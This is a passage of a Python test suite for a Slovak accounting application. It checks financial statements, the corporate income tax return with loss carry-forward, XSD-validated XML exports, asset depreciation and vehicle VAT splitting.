    ent("2031-01-01", "221", "701", 10000, kind="PS"); ent("2031-01-01", "701", "411", 10000, kind="PS")
    doc = lambda kind, partner, num, amount, acct, due: C.post(V + "/documents", json={"kind": kind, "partner": partner, "ext_number": num, "vs": num,
        "date_issue": "2031-06-01", "date_due": due, "post": True, "lines": [{"account": acct, "base": amount}]}).json()
    a = doc("FV", "Odberateľ A", "310001", 1000, "602", "2033-06-30")          # splatná neskôr ako rok po závierke
    b = doc("FV", "Odberateľ B", "310002", 500, "602", "2031-06-15")
    c = doc("FP", "Dodávateľ C", "320001", 300, "518", "2031-06-15")
    ent("2031-07-01", "221", "311", 800, partner_id=b["partner_id"], ref="310002")      # preplatok odberateľa 300
    ent("2031-07-02", "321", "221", 450, partner_id=c["partner_id"], ref="320001")      # preplatok dodávateľovi 150
    ent("2031-08-01", "221", "602", 6000); ent("2031-08-02", "518", "221", 2000)
    ent("2031-09-01", "341.100", "221", 250); ent("2031-09-02", "341.200", "221", 40)
    muj = C.get(V + "/reports/statements?form=MUJ").json()
    s = muj["suvaha"]
    assert muj["diff"] == 0 and not muj["wrong_side"] and s["r16"] == 1000 and s["r18"] == 150 and s["r39"] == 300      # nič záporné, dlhodobé oddelené
    assert sum("Preplatky" in n for n in muj["notes"]) == 2 and any("dlhodobé" in n for n in muj["notes"])
    pod = C.get(V + "/reports/statements?form=POD").json()
    A, P, VZ = pod["aktiva"], pod["pasiva"], pod["vzas"]
    assert pod["diff"] == 0 and pod["result_gap"] == 0 and not pod["unknown_accounts"]
    assert A["45"][2] == 1000 and A["57"][2] == 150 and A["41"][2] == 1000 and P["126"] == 300 and A["63"][2] == 290    # 341 na MD = daňová pohľadávka
    assert A["1"][2] == s["r01"] and P["80"] == s["r25"] and P["100"] == VZ["61"] == muj["vzas"]["r38"] == 5200         # POD a MUJ sa zhodujú
    assert VZ["5"] == 7500 and VZ["14"] == 2300 and VZ["1"] == 7500 and pod["labels"]["A"]["45"]["text"].startswith("Ostatné pohľadávky z obchodného styku")
    for f in ("MUJ", "POD"):
        assert C.get(V + f"/export/statements.xlsx?form={f}").content[:2] == b"PK"
    # daň: odpočet straty z evidencie, preddavky a zahraničná daň z denníka
    C.post(V + "/tax-losses", json={"year": 2025, "amount": 9999}); C.post(V + "/tax-losses", json={"year": 2029, "amount": 4000})
    t = C.post(V + "/reports/dppo", json={}).json()
    assert t["r400"] == 5200 and t["mikro"] and t["r410"] == 4000 and t["r500"] == 1200                                # mikrodaňovník: do výšky základu
    assert {l["year"]: (l["available"], l["expired"]) for l in t["losses"]} == {2025: (0.0, True), 2029: (4000.0, False)}   # strata 2025 už prepadla
    assert t["preddavky"] == 250 and t["zahranicna_dan_dennik"] == 40 and t["r710"] == min(40, t["r600"])
    half = C.post(V + "/reports/dppo", json={"mikro": False}).json()
    assert half["loss_limit"] == 2600 and half["r410"] == 2600                                                          # inak najviac 50 % základu
    assert C.post(V + "/reports/dppo", json={"strata_odpocet": 100, "preddavky": 0}).json()["r410"] == 100             # ručný vstup má prednosť
    rec = C.post(V + "/reports/dppo/record", json={"mikro": False}).json()
    assert rec["loss_used"] == 2600 and {l["year"]: l["available"] for l in rec["register"]}[2029] == 1400              # zvyšok na ďalší rok


def _xsd_ok(xml: bytes, name: str):
    from lxml import etree
    schema = etree.XMLSchema(etree.parse(str(pathlib.Path(__file__).parent.parent / "app" / "data" / "xsd" / name)))
    doc = etree.fromstring(xml)
    assert schema.validate(doc), schema.error_log
    return doc


def test_filing_xml_pdf_dppo_rows_and_prior_loss_use():
    cid = C.post("/api/v1/companies", json={"name": "Podania test s. r. o.", "vat_payer": 0, "year": 2033, "dic": "2120000001", "ico": "50000001",
                                            "street": "Hlavná", "street_no": "1", "zip": "811 01", "city": "Bratislava",
                                            "reg_text": "OR MS BA III, Oddiel: Sro, Vložka číslo: 123456/B"}).json()["id"]
    V = f"/api/v1/c/{cid}"
    ent = lambda date, md, d, amount, **k: C.post(V + "/entries", json={"date": date, "md": md, "d": d, "amount": amount, "text": "t", **k}).json()
    ent("2033-01-01", "221", "701", 20000, kind="PS"); ent("2033-01-01", "701", "411", 20000, kind="PS")
    ent("2033-02-01", "022", "221", 12000); ent("2033-12-31", "551", "082", 3000)
    ent("2033-06-01", "221", "602", 90000)
    a = ent("2033-06-02", "513", "221", 400, pp=400)                          # bez riadka: návrh tab. A r. 6
    b = ent("2033-06-03", "548", "221", 250, pp=250, dppo_row="a03")          # zadané v denníku, zjednotí sa na A3
    c = ent("2033-06-04", "221", "668", 100, op=100)                          # bez riadka: r. 290
    assert C.post(V + "/entries", json={"date": "2033-06-05", "md": "548", "d": "221", "amount": 1, "pp": 1, "dppo_row": "999"}).status_code == 400
    assert C.get(V + "/export/uz.xml?form=POD").status_code == 400              # chýba SK NACE
    C.patch(V, json={"nace": "62.02.0", "nace_text": "Poradenstvo týkajúce sa počítačov"})
    # účtovná závierka: POD aj MUJ prejdú schémou finančnej správy, korekcia je kladná, netto = brutto - korekcia
    d = _xsd_ok(C.get(V + "/export/uz.xml?form=POD&zostavena=2034-03-15&typ=riadna").content, "uzpod-2014.xsd")
    g = lambda path: d.findtext(path)
    assert (g("telo/ucPod1Suvaha/r014/s1"), g("telo/ucPod1Suvaha/r014/s2"), g("telo/ucPod1Suvaha/r014/s3")) == ("12000", "3000", "9000")
    assert g("telo/ucPod1Suvaha/r001/s3") == g("telo/ucPod1Suvaha/r079/s5") and g("telo/ucPod1Suvaha/r100/s5") == g("telo/ucPod2VykazZS/r61/s1") == "86450"
    assert g("hlavicka/datumK/rok") == "2033" and g("hlavicka/typUzavierky/mala") == "1" and g("hlavicka/datZostavenia") == "15.03.2034"
    assert [e.text for e in d.findall("hlavicka/uctJednotka/sidlo/oznObchodReg/riadok")] == ["OR MS BA III, Oddiel: Sro, Vložka čís", "lo: 123456/B"]
    assert g("hlavicka/uctJednotka/sidlo/psc") == "81101" and g("hlavicka/bPredObdobie/od/rok") in ("", None)
    m = _xsd_ok(C.get(V + "/export/uz.xml?form=MUJ&typ=priebezna&date_to=2033-06-30").content, "uzmuj-2014.xsd")
    assert m.findtext("hlavicka/typUzavierky/priebezna") == "1" and m.findtext("hlavicka/obdobie/do/mesiac") == "6"
    assert m.findtext("telo/ucMuj1Suvaha/r01/s1") == m.findtext("telo/ucMuj1Suvaha/r24/s1")
    # PDF na tlačive finančnej správy: správny počet strán, hodnoty na svojich stranách, žiadne formulárové polia
    import io
    from pypdf import PdfReader
    for f, pages, total_page in (("POD", 12, 1), ("MUJ", 5, 1)):
        pdf = PdfReader(io.BytesIO(C.get(V + f"/export/uz.pdf?form={f}&zostavena=2034-03-15").content))
        squeeze = lambda i: "".join(pdf.pages[i].extract_text().split())
        assert len(pdf.pages) == pages and "/AcroForm" not in pdf.trailer["/Root"]
        assert "2120000001" in squeeze(0) and "Podaniatests.r.o." in squeeze(0) and "81101" in squeeze(0) and "150334" in squeeze(0)
        assert "2120000001" in squeeze(total_page) and "50000001" in squeeze(total_page) and g("telo/ucPod1Suvaha/r001/s3") in squeeze(total_page)
        assert "86450" in squeeze(pages - 1)                                     # výsledok hospodárenia po zdanení na poslednej strane
    # DPPO: riadky priznania z denníka, návrhy a ručné zaradenie
    t = C.post(V + "/reports/dppo", json={}).json()
    rows = {i["id"]: (i["row"], i["row_auto"]) for i in t["items"]}
    assert rows == {a["id"]: ("A6", True), b["id"]: ("A3", False), c["id"]: ("290", True)}
    assert t["tabA"]["r06"] == 400 and t["tabA"]["r03"] == 250 and t["r130"] == t["tabA"]["r17"] == 650 and t["r200"] == 650 and t["r290"] == t["r300"] == 100
    C.patch(V + f"/entries/{a['id']}", json={"dppo_row": "180"})
    t = C.post(V + "/reports/dppo", json={}).json()
    assert t["r180"] == 400 and t["r130"] == 250 and t["r200"] == 650 and t["r400"] == round(t["r100"] + 650 - 100, 2)
    # strata s časťou uplatnenou pred evidenciou: do odpočtu aj do tabuľky D ide len zostatok
    assert C.post(V + "/tax-losses", json={"year": 2031, "amount": 10000, "used_prior": 12000}).status_code == 400
    C.post(V + "/tax-losses", json={"year": 2031, "amount": 10000, "used_prior": 6000})
    t = C.post(V + "/reports/dppo", json={"mikro": True}).json()
    assert t["r410"] == 4000 and t["tabD"] == [{"od": "01.01.2031", "do": "31.12.2031", "r01": 10000, "r02": 4000, "r03": 0, "r04": 6000}]
    assert t["losses"][0]["used_before"] == 6000 and t["r1050"] == max(t["r800"], t["r810"]) and t["r1100"] == t["r1050"]
    x = _xsd_ok(C.get(V + "/export/dppo.xml?inputs=" + json.dumps({"mikro": True})).content, "dppo2026.xsd")
    assert x.findtext("telo/r410") == "4000" and x.findtext("telo/tabD/tabDs04/r01") == "10000" and x.findtext("telo/tabD/tabDs09/r02") == "4000"
    assert x.findtext("telo/tabA/r03") == "250" and x.findtext("telo/r180") == "400" and x.findtext("hlavicka/mikrodanovnikPar2w") == "1"
    assert x.findtext("hlavicka/skNace/k1") == "62" and x.findtext("telo/tabF/r03") == x.findtext("telo/r100") and x.findtext("telo/cast8/c8paragraf50") == "1"
    assert C.get(V + "/export/dppo.pdf").content[:5] == b"%PDF-"
    assert b"<pocetPriloh>3</pocetPriloh>" in C.get(V + "/export/dppo.xml?inputs=" + json.dumps({"pocet_priloh": "3", "datum": "2034-03-20"})).content
    # oznámenie o predĺžení lehoty: koniec mesiaca, najviac 3 mesiace, pri príjmoch zo zahraničia 6
    o = _xsd_ok(C.get(V + "/export/ozn493.xml?lehota=2034-06-30").content, "ozn493_2024.xsd")
    assert o.findtext("hlavicka/novaLehota/predlzenie493a") == "1" and o.findtext("hlavicka/novaLehota/datumLehota") == "30.06.2034" and o.findtext("hlavicka/zaRok") == "2033"
    assert C.get(V + "/export/ozn493.xml?lehota=2034-09-30").status_code == 400 and C.get(V + "/export/ozn493.xml?lehota=2034-06-15").status_code == 400
    assert C.get(V + "/export/ozn493.xml?lehota=2034-09-30&zahranicie=1").status_code == 200


def test_chart_of_accounts_and_pod_row_per_analytic():
    cid = C.post("/api/v1/companies", json={"name": "Rozvrh test s. r. o.", "vat_payer": 0, "year": 2035}).json()["id"]
    V = f"/api/v1/c/{cid}"
    ent = lambda date, md, d, amount, **k: C.post(V + "/entries", json={"date": date, "md": md, "d": d, "amount": amount, "text": "t", **k}).json()
    ent("2035-01-01", "221", "701", 5000, kind="PS"); ent("2035-01-01", "701", "411", 5000, kind="PS")
    ent("2035-03-01", "311.100", "602", 1000); ent("2035-03-02", "311.200", "602", 400); ent("2035-03-03", "311", "602", 50)
    acc = {a["number"]: a for a in C.get(V + "/accounts").json()}
    assert {"221", "311", "311.100", "311.200", "411", "602", "701"} <= set(acc) and "012" not in acc          # rozvrh = len používané účty
    assert acc["311"]["ks"] == 1450 and acc["311"]["entries"] == 3 and acc["311.100"]["ks"] == 1000 and acc["311.100"]["analytic"]
    assert acc["311"]["pod_default"] == "aktíva r. 57" and {55, 56, 57} <= {o["n"] for o in acc["311"]["pod_options"]} and acc["602"]["kind"] == "výnosový"
    full = {a["number"]: a for a in C.get(V + "/accounts?all=1").json()}
    assert "012" in full and not full["012"]["member"] and len(full) > len(acc) + 100
    # pridanie, premenovanie, ručné zaradenie, mazanie
    assert C.post(V + "/accounts", json={"number": "321.500", "name": ""}).json()["name"] == full["321"]["name"]     # analytika dedí názov
    assert C.post(V + "/accounts", json={"number": "31", "name": "x"}).status_code == 400
    assert C.post(V + "/accounts", json={"number": "999.1", "name": "x"}).status_code == 400                        # syntetický účet nie je v osnove
    assert C.post(V + "/accounts", json={"number": "319", "name": "Vlastné pohľadávky"}).status_code == 400         # syntetické účty len z rámcovej osnovy
    C.patch(V + "/accounts/311.100", json={"name": "Odberatelia - prepojené osoby", "note": "skupina"})
    C.patch(V + "/accounts/012", json={"in_chart": True})
    acc = {a["number"]: a for a in C.get(V + "/accounts").json()}
    assert acc["311.100"]["name"] == "Odberatelia - prepojené osoby" and "012" in acc and "321.500" in acc and "319" not in acc
    assert C.delete(V + "/accounts/311.100").status_code == 400 and C.delete(V + "/accounts/221").status_code == 400
    assert C.delete(V + "/accounts/321.500").status_code == 200
    # riadok Úč POD na analytike: 311.100 ide do r. 55 (prepojené osoby), zvyšok 311 ostáva v r. 57
    assert C.patch(V + "/accounts/311.100", json={"pod_row": 126}).status_code == 400                               # pasívny riadok tlačivo pre 311 nepripúšťa
    before = C.get(V + "/reports/statements?form=POD").json()
    assert before["aktiva"]["57"][2] == 1450 and before["aktiva"]["55"][2] == 0
    C.patch(V + "/accounts/311.100", json={"pod_row": 55})
    after = C.get(V + "/reports/statements?form=POD").json()
    assert after["aktiva"]["55"][2] == 1000 and after["aktiva"]["57"][2] == 450 and after["aktiva"]["54"][2] == 1450 and after["diff"] == 0
    assert after["aktiva"]["1"] == before["aktiva"]["1"]
    C.patch(V + "/accounts/311.100", json={"pod_row": None})
    assert C.get(V + "/reports/statements?form=POD").json()["aktiva"]["57"][2] == 1450
    assert C.get(V + "/export/chart.xlsx").content[:2] == b"PK"
    assert "311.100" in [a["number"] for a in C.get(V + "/lookups").json()["accounts"]]


def test_loss_limit_applies_to_each_loss_separately():
    cid = C.post("/api/v1/companies", json={"name": "Straty test s. r. o.", "vat_payer": 0, "year": 2036}).json()["id"]
    V = f"/api/v1/c/{cid}"
    C.post(V + "/entries", json={"date": "2036-06-01", "md": "221", "d": "602", "amount": 100000, "text": "t"})
    C.post(V + "/tax-losses", json={"year": 2033, "amount": 80000}); C.post(V + "/tax-losses", json={"year": 2034, "amount": 30000})
    t = C.post(V + "/reports/dppo", json={"mikro": False}).json()                 # ZD 100 000: 50 000 + 30 000 = 80 000
    assert t["r400"] == 100000 and [l["used_now"] for l in t["losses"]] == [50000, 30000] and t["r410"] == 80000
    C.post(V + "/tax-losses", json={"year": 2035, "amount": 90000})
    t = C.post(V + "/reports/dppo", json={"mikro": False}).json()                 # tretia strata už len do zvyšku základu dane
    assert [l["used_now"] for l in t["losses"]] == [50000, 30000, 20000] and t["r410"] == 100000 and t["r500"] == 0


def test_assets_accounting_and_tax_depreciation_takeover_disposal_dppo():
    cid = C.post("/api/v1/companies", json={"name": "Majetok test s. r. o.", "vat_payer": 0, "year": 2037, "dic": "2120000002", "ico": "50000002",
                                            "zip": "81101", "city": "Bratislava", "nace": "62.02.0"}).json()["id"]
    V = f"/api/v1/c/{cid}"
    ent = lambda date, md, d, amount, **k: C.post(V + "/entries", json={"date": date, "md": md, "d": d, "amount": amount, "text": "t", **k}).json()
    ent("2037-01-01", "221", "701", 90000, kind="PS"); ent("2037-01-01", "701", "411", 90000, kind="PS"); ent("2037-06-01", "221", "602", 200000)
    # 1. nový stroj: 12 000 EUR, zaradený 15.3.2037, účtovne 48 mesiacov, daňovo skupina 2 rovnomerne (6 rokov)
    ent("2037-03-15", "022", "221", 12000)
    a = C.post(V + "/assets", json={"name": "CNC fréza", "account": "022", "date_in": "2037-03-15", "cost": 12000, "acc_months": 48, "tax_group": 2})
    assert a.status_code == 200, a.text
    a = a.json()
    aid = a["asset"]["id"]
    assert a["asset"]["dep_account"] == "082" and len(a["items"]) == 48 and a["items"][0]["period"] == "2037-03" and a["items"][0]["amount"] == 250
    assert [(t["year"], t["amount"]) for t in a["tax"]] == [(2037, 1666.67)] + [(y, 2000) for y in range(2038, 2043)] + [(2043, 333.33)]
    assert a["tax"][-1]["zc"] == 0 and a["tax"][0]["zc"] == 10333.33
    # 2. zrýchlené odpisovanie v skupine 2 (koeficienty 6 a 7), v skupine 1 ho zákon nepripúšťa
    z = C.post(V + "/assets", json={"name": "Lis", "account": "022", "date_in": "2037-03-01", "cost": 12000, "acc_months": 72, "tax_group": 2, "tax_method": "Z"}).json()
    assert [t["amount"] for t in z["tax"]] == [1666.67, 3333.33, 2666.67, 2000, 1333.33, 666.67, 333.33]
    assert C.post(V + "/assets", json={"name": "x", "date_in": "2037-03-01", "cost": 5000, "acc_months": 48, "tax_group": 1, "tax_method": "Z"}).status_code == 400
    C.delete(V + f"/assets/{z['asset']['id']}")
    # 3. auto prevzaté z iného softvéru k 1.1.2037: účtovná cena 30 000 (vrátane neodpočítanej DPH), daňová 27 000, uznaných 80 %
    car = C.post(V + "/assets", json={"name": "Osobné auto", "account": "022", "date_in": "2035-07-10", "cost": 30000, "acc_months": 60, "tax_cost": 27000,
                                      "tax_group": 1, "tax_share": 80, "takeover_date": "2037-01-01", "acc_dep_before": 9000,
                                      "tax_dep_before": 10125, "tax_years_before": 2}).json()
    assert car["items"][0]["period"] == "2037-01" and len(car["items"]) == 42 and car["items"][0]["amount"] == 500      # nič do minulosti, zvyšok 21 000 na 42 mesiacov
    assert [(t["year"], t["amount"], t["deductible"]) for t in car["tax"]] == [(2037, 6750, 5400), (2038, 6750, 5400), (2039, 3375, 2700)]
    # majetok so dňom prevzatia v minulom roku: hromadné účtovanie do rokov pred bežným rokom nejde a zoznam na to upozorní
    old = C.post(V + "/assets", json={"name": "Starý stôl", "account": "022", "date_in": "2036-06-15", "cost": 2400, "acc_months": 24, "takeover_date": "2036-06-15"}).json()
    r = C.post(V + "/assets/post-due", json={"upto": "2036-12-31"}).json()
    assert r["documents"] == 0 and r["skipped"][0]["months"] == 7 and C.get(V + "/assets").json()["before_year"][0]["first"] == "2036-06"
    C.patch(V + f"/assets/{old['asset']['id']}", json={"takeover_date": "2037-01-01", "acc_dep_before": 700})
    assert C.get(V + "/assets").json()["before_year"] == []
    C.delete(V + f"/assets/{old['asset']['id']}")
    # účtovanie po mesiacoch: jeden doklad za mesiac, do minulosti pred prevzatím nič
    assert C.post(V + "/assets/post-due", json={"upto": "2037-04-30"}).json()["documents"] == 4
    assert C.post(V + "/assets/post-due", json={"upto": "2037-04-30"}).json()["documents"] == 0
    j = [e for e in C.get(V + "/journal?limit=500").json() if e["md"] == "551"]
    assert sorted({e["date"] for e in j}) == ["2037-01-31", "2037-02-28", "2037-03-31", "2037-04-30"] and sum(e["amount"] for e in j) == 4 * 500 + 2 * 250
    C.post(V + "/assets/post-due", json={"upto": "2037-12-31"})
    L = C.get(V + "/assets").json()
    rows = {r["name"]: r for r in L["rows"]}
    assert rows["CNC fréza"]["acc_dep"] == 2500 and rows["CNC fréza"]["acc_zc"] == 9500 and rows["CNC fréza"]["tax_year"] == 1666.67
    assert rows["Osobné auto"]["acc_dep"] == 15000 and rows["Osobné auto"]["tax_year"] == 5400 and rows["Osobné auto"]["tax_zc"] == 10125
    # priznanie: tabuľka B a rozdiel účtovných a daňových odpisov do r. 150
    assert L["tab_b"] == {"r01": 8500, "r02": 7066.67, "r04": 0, "r05": 0, "r06": 7066.67, "r150": 1433.33, "r250": 0, "count": 2, "unposted": 0}
    t = C.post(V + "/reports/dppo", json={}).json()
    assert t["r150"] == 1433.33 and t["r200"] == 1433.33 and t["r100"] == 200000 - 8500 and t["r400"] == round(191500 + 1433.33, 2)
    x = _xsd_ok(C.get(V + "/export/dppo.xml").content, "dppo2026.xsd")
    assert x.findtext("telo/tabB/r01") == "8500" and x.findtext("telo/tabB/r06") == "7066.67" and x.findtext("telo/r150") == "1433.33"
    # prerušenie daňového odpisovania a ručný odpis
    C.patch(V + f"/assets/{aid}", json={"tax_pause": [2038], "tax_manual": {"2039": 500}})
    tx = {t["year"]: t for t in C.get(V + f"/assets/{aid}").json()["tax"]}
    assert tx[2038]["amount"] == 0 and tx[2038]["note"] == "prerušené" and tx[2039]["amount"] == 500 and tx[2040]["amount"] == 2000 and max(tx) == 2044 and tx[2044]["amount"] == 1833.33
    C.patch(V + f"/assets/{aid}", json={"tax_pause": [], "tax_manual": {}})
    # zmena doby odpisovania rozloží zvyšok na nezaúčtované mesiace; zaúčtované ostávajú
    c2 = C.patch(V + f"/assets/{aid}", json={"acc_months": 34}).json()
    assert round(sum(i["amount"] for i in c2["items"]), 2) == 12000 and len(c2["items"]) == 34 and c2["items"][0]["doc_id"] and c2["items"][10]["amount"] == round(9500 / 24, 2)
    assert C.patch(V + f"/assets/{aid}", json={"date_in": "2037-05-01"}).status_code == 400
    # vyradenie predajom 20.2.2038: odpis za január, zostatková cena na 541, odúčtovanie 082/022
    d = C.post(V + f"/assets/{car['asset']['id']}/dispose", json={"date": "2038-02-20", "kind": "predaj", "prorata": True}).json()
    assert d["acc_zc"] == 14500 and d["tax_zc"] == round(27000 - 10125 - 6750 - 562.5, 2)
    j = C.get(V + "/journal?limit=500").json()
    assert [(e["md"], e["d"], e["amount"]) for e in j if e["date"] == "2038-02-20"] == [("541", "082", 14500), ("082", "022", 30000)]
    assert C.get(V + "/assets?year=2038").json()["tab_b"]["r05"] == 450                     # pomerná časť 1/12 z 6 750, uznaných 80 %
    assert C.delete(V + f"/assets/{aid}").status_code == 400


def test_vehicles_vat_and_income_tax_regimes():
    cid = C.post("/api/v1/companies", json={"name": "Vozidlá test s. r. o.", "vat_payer": 1, "year": 2038, "ic_dph": "SK2120000003"}).json()["id"]
    V = f"/api/v1/c/{cid}"
    car = C.post(V + "/vehicles", json={"plate": "ba 123 xy", "name": "Octavia"}).json()
    assert car["plate"] == "BA123XY" and car["vat_pct"] == 50 and car["tax_pct"] == 80
    full = C.post(V + "/vehicles", json={"plate": "BA999ZZ", "name": "Dodávka s knihou jázd", "vat_pct": 100, "tax_pct": 100}).json()
    assert C.post(V + "/vehicles", json={"plate": "BA 123 XY"}).status_code == 400
    doc = lambda ext, lines, date="2038-11-05": C.post(V + "/documents", json={"kind": "FP", "partner": "Dodávateľ", "ext_number": ext, "vs": ext, "date_issue": date,
                                                                                   "post": True, "lines": lines})
    rows = lambda did: [(e["md"], e["d"], e["amount"], e["vat_part"], e["pp"], e["dppo_row"]) for e in C.get(V + "/journal?limit=500").json() if e["doc_id"] == did]
    # blok PHM 100 + 23 DPH: 50 % DPH odpočítaná, 20 % základu a celá neodpočítaná DPH nedaňové (tab. A r. 3)
    d1 = doc("B1", [{"account": "501", "base": 100, "vat_code": "N23B", "vehicle": "BA123XY", "text": "PHM"}]).json()["id"]
    assert sorted(rows(d1)) == sorted([("501", "321", 100, "Z", 20, "A3"), ("501", "321", 11.5, "N", 11.5, "A3"), ("343", "321", 11.5, "D", 0, None)])
    # servis na faktúru: riadok priznania A15 (§ 19 ods. 2 písm. t)); vozidlo s plným režimom sa nedelí
    d2 = doc("F2", [{"account": "511", "base": 200, "vat_code": "N23", "vehicle": "BA123XY", "text": "Servis"},
                    {"account": "501", "base": 50, "vat_code": "N23", "vehicle": "BA999ZZ", "text": "Nafta dodávka"}]).json()["id"]
    assert sorted(rows(d2)) == sorted([("511", "321", 200, "Z", 40, "A15"), ("511", "321", 23, "N", 23, "A15"), ("343", "321", 23, "D", 0, None),
                                       ("501", "321", 50, "Z", 0, None), ("343", "321", 11.5, "D", 0, None)])
    assert doc("F3", [{"account": "501", "base": 10, "vat_code": "N23", "vehicle": "XX000XX"}]).status_code == 400
    # DPH: odpočet len odpočítanej časti; kontrolný výkaz ukazuje celý základ a daň z dokladu a odpočet zvlášť
    vat = C.get(V + "/vat/2038-11").json()
    assert vat["dph"]["rows"]["r21"] == 46 and vat["kv"]["b3_total"] == {"z": 100, "d": 23, "o": 11.5}
    b2 = vat["kv"]["sections"]["B2"][0]
    assert (b2["z"], b2["d"], b2["o"]) == (250, 57.5, 34.5)
    assert 'Z="250" D="57.5" S="23" O="34.5"' in C.get(V + "/vat/2038-11/kv.xml").text
    # priznanie DPPO: nedaňové časti v tabuľke A
    t = C.post(V + "/reports/dppo", json={}).json()
    assert t["tabA"]["r03"] == 31.5 and t["tabA"]["r15"] == 63 and t["r130"] == 94.5
    # voľba: neodpočítaná DPH ako daňový výdavok v uznanom podiele
    C.patch(V + f"/vehicles/{car['id']}", json={"nd_vat_tax": 1})
    d3 = doc("B4", [{"account": "501", "base": 100, "vat_code": "N23B", "vehicle": "BA123XY"}], "2038-12-01").json()["id"]
    assert ("501", "321", 11.5, "N", 2.3, "A3") in rows(d3)
    C.patch(V + f"/vehicles/{car['id']}", json={"nd_vat_tax": 0})
    # obstaranie vozidla: neodpočítaná DPH zvyšuje obstarávaciu cenu, pripočítateľná položka nevzniká
    d4 = doc("F5", [{"account": "042", "base": 20000, "vat_code": "N23", "vehicle": "BA123XY", "text": "Kúpa vozidla"}], "2038-12-02").json()["id"]
    assert sorted(rows(d4)) == sorted([("042", "321", 20000, "Z", 0, None), ("042", "321", 2300, "N", 0, None), ("343", "321", 2300, "D", 0, None)])
    # operatívny lízing vozidla: splátka sa delí rovnako
    s = C.post(V + "/schedules", json={"kind": "op_lease", "name": "Lízing Octavia", "partner": "Lízingovka", "vs": "777", "start_date": "2038-12-01", "initial": False,
                                       "params": {"monthly": 400, "principal": 400, "n": 2, "first_due": "2038-12-10", "vat_rate": 23, "vat_on_installments": True, "vehicle": "BA123XY"}}).json()
    C.post(V + "/schedules/post-due?upto=2038-12-31")
    lease = [(e["md"], e["d"], e["amount"], e["vat_part"], e["pp"], e["dppo_row"]) for e in C.get(V + "/journal?limit=500").json() if e["date"] == "2038-12-10"]
    assert sorted(lease) == sorted([("518", "321", 400, "Z", 80, "A15"), ("518", "321", 46, "N", 46, "A15"), ("343", "321", 46, "D", 0, None)])
    L = {v["plate"]: v for v in C.get(V + "/vehicles").json()}
    assert L["BA123XY"]["cost"] == 100 + 11.5 + 200 + 23 + 100 + 11.5 + 400 + 46 and L["BA123XY"]["vat_nd"] == 11.5 + 23 + 11.5 + 2300 + 46 and L["BA999ZZ"]["pp"] == 0
    assert C.delete(V + f"/vehicles/{car['id']}").status_code == 400
    # neplatiteľ DPH: len daňovo uznaný podiel
    c2 = C.post("/api/v1/companies", json={"name": "Neplatiteľ auto s. r. o.", "vat_payer": 0, "year": 2038}).json()["id"]
    C.post(f"/api/v1/c/{c2}/vehicles", json={"plate": "KE111AA"})
    d = C.post(f"/api/v1/c/{c2}/documents", json={"kind": "FP", "partner": "Pumpa", "ext_number": "B9", "date_issue": "2038-05-05", "post": True,
                                                  "lines": [{"account": "501", "base": 123, "vehicle": "KE111AA"}]}).json()["id"]
    assert [(e["md"], e["amount"], e["pp"], e["dppo_row"]) for e in C.get(f"/api/v1/c/{c2}/journal").json() if e["doc_id"] == d] == [("501", 123, 24.6, "A3")]


def test_vehicle_on_journal_row_splits_and_tags():
    cid = C.post("/api/v1/companies", json={"name": "Denník auto s. r. o.", "vat_payer": 1, "year": 2039}).json()["id"]
    V = f"/api/v1/c/{cid}"
    C.post(V + "/vehicles", json={"plate": "BA555AA", "name": "Súkromné auto konateľa"})
    # jeden riadok v denníku: základ s kódom DPH a vozidlom - program doplní PP a doúčtuje obe časti DPH do toho istého dokladu
    e = C.post(V + "/entries", json={"date": "2039-03-05", "md": "501", "d": "321", "amount": 100, "text": "PHM", "vat_code": "N23B", "vehicle": "BA555AA", "partner": "Pumpa"}).json()
    assert (e["vat_part"], e["pp"], e["dppo_row"], e["vehicle"]) == ("Z", 20, "A3", "BA555AA")
    rows = sorted((r["md"], r["d"], r["amount"], r["vat_part"], r["pp"], r["vehicle"]) for r in C.get(V + "/journal").json() if r["doc_id"] == e["doc_id"])
    assert rows == sorted([("501", "321", 100, "Z", 20, "BA555AA"), ("343", "321", 11.5, "D", 0, "BA555AA"), ("501", "321", 11.5, "N", 11.5, "BA555AA")])
    # riadok s vyplneným Z/D sa nedelí - vozidlo je len označenie; označiť sa dá aj dodatočne a zrušiť prázdnou hodnotou
    m = C.post(V + "/entries", json={"date": "2039-03-06", "md": "501", "d": "321", "amount": 50, "text": "PHM ručne", "vat_code": "N23B", "vat_part": "Z", "pp": 10}).json()
    assert len([r for r in C.get(V + "/journal").json() if r["doc_id"] == m["doc_id"]]) == 1 and m["vehicle"] is None
    C.patch(V + f"/entries/{m['id']}", json={"vehicle": "ba 555 aa"})
    v = C.get(V + "/vehicles").json()[0]
    assert v["cost"] == 100 + 11.5 + 50 and v["pp"] == 20 + 11.5 + 10 and v["vat_deducted"] == 11.5 and v["docs"] == 2
    C.patch(V + f"/entries/{m['id']}", json={"vehicle": ""})
    assert C.get(V + "/vehicles").json()[0]["cost"] == 111.5
    assert C.post(V + "/entries", json={"date": "2039-03-07", "md": "501", "d": "321", "amount": 5, "vehicle": "ZZ000ZZ"}).status_code == 400
    # tri riadky napísané ručne (základ, odpočítaná DPH, neodpočítaná DPH bez kódu DPH): stačí vozidlo na riadku základu
    # a kontrolný výkaz ukáže daň z dokladu v plnej výške a odpočet v odpočítanej
    h = C.post(V + "/entries", json={"date": "2039-05-05", "md": "501", "d": "321", "amount": 200, "text": "PHM", "vat_code": "N23B", "vat_part": "Z", "pp": 40, "vehicle": "BA555AA"}).json()
    for row in ({"md": "343", "d": "321", "amount": 23, "vat_code": "N23B", "vat_part": "D"}, {"md": "501", "d": "321", "amount": 23, "pp": 23}):
        C.post(V + "/entries", json={"date": "2039-05-05", "doc_number": h["doc_number"], "text": "PHM", **row})
    vat = C.get(V + "/vat/2039-05").json()
    assert vat["kv"]["b3_total"] == {"z": 200, "d": 46, "o": 23} and vat["dph"]["rows"]["r21"] == 23
    assert C.get(V + "/vat/2039-03").json()["kv"]["b3_total"] == {"z": 150, "d": 23, "o": 11.5}         # marec: 100 s vozidlom (daň 23, odpočet 11,50) + 50 bez vozidla a bez dane


def test_motor_vehicle_tax_return():
    cid = C.post("/api/v1/companies", json={"name": "Autá DzMV s. r. o.", "vat_payer": 0, "year": 2026}).json()["id"]
    V = f"/api/v1/c/{cid}"
    C.patch(V, json={"dic": "2120000001", "street": "Hlavná", "street_no": "1", "zip": "811 01", "city": "Bratislava", "oud": "8000000007", "iban": "SK3112000000198742637541"})
    mk = lambda plate, **kw: C.post(V + "/vehicles", json={"plate": plate, **kw}).json()
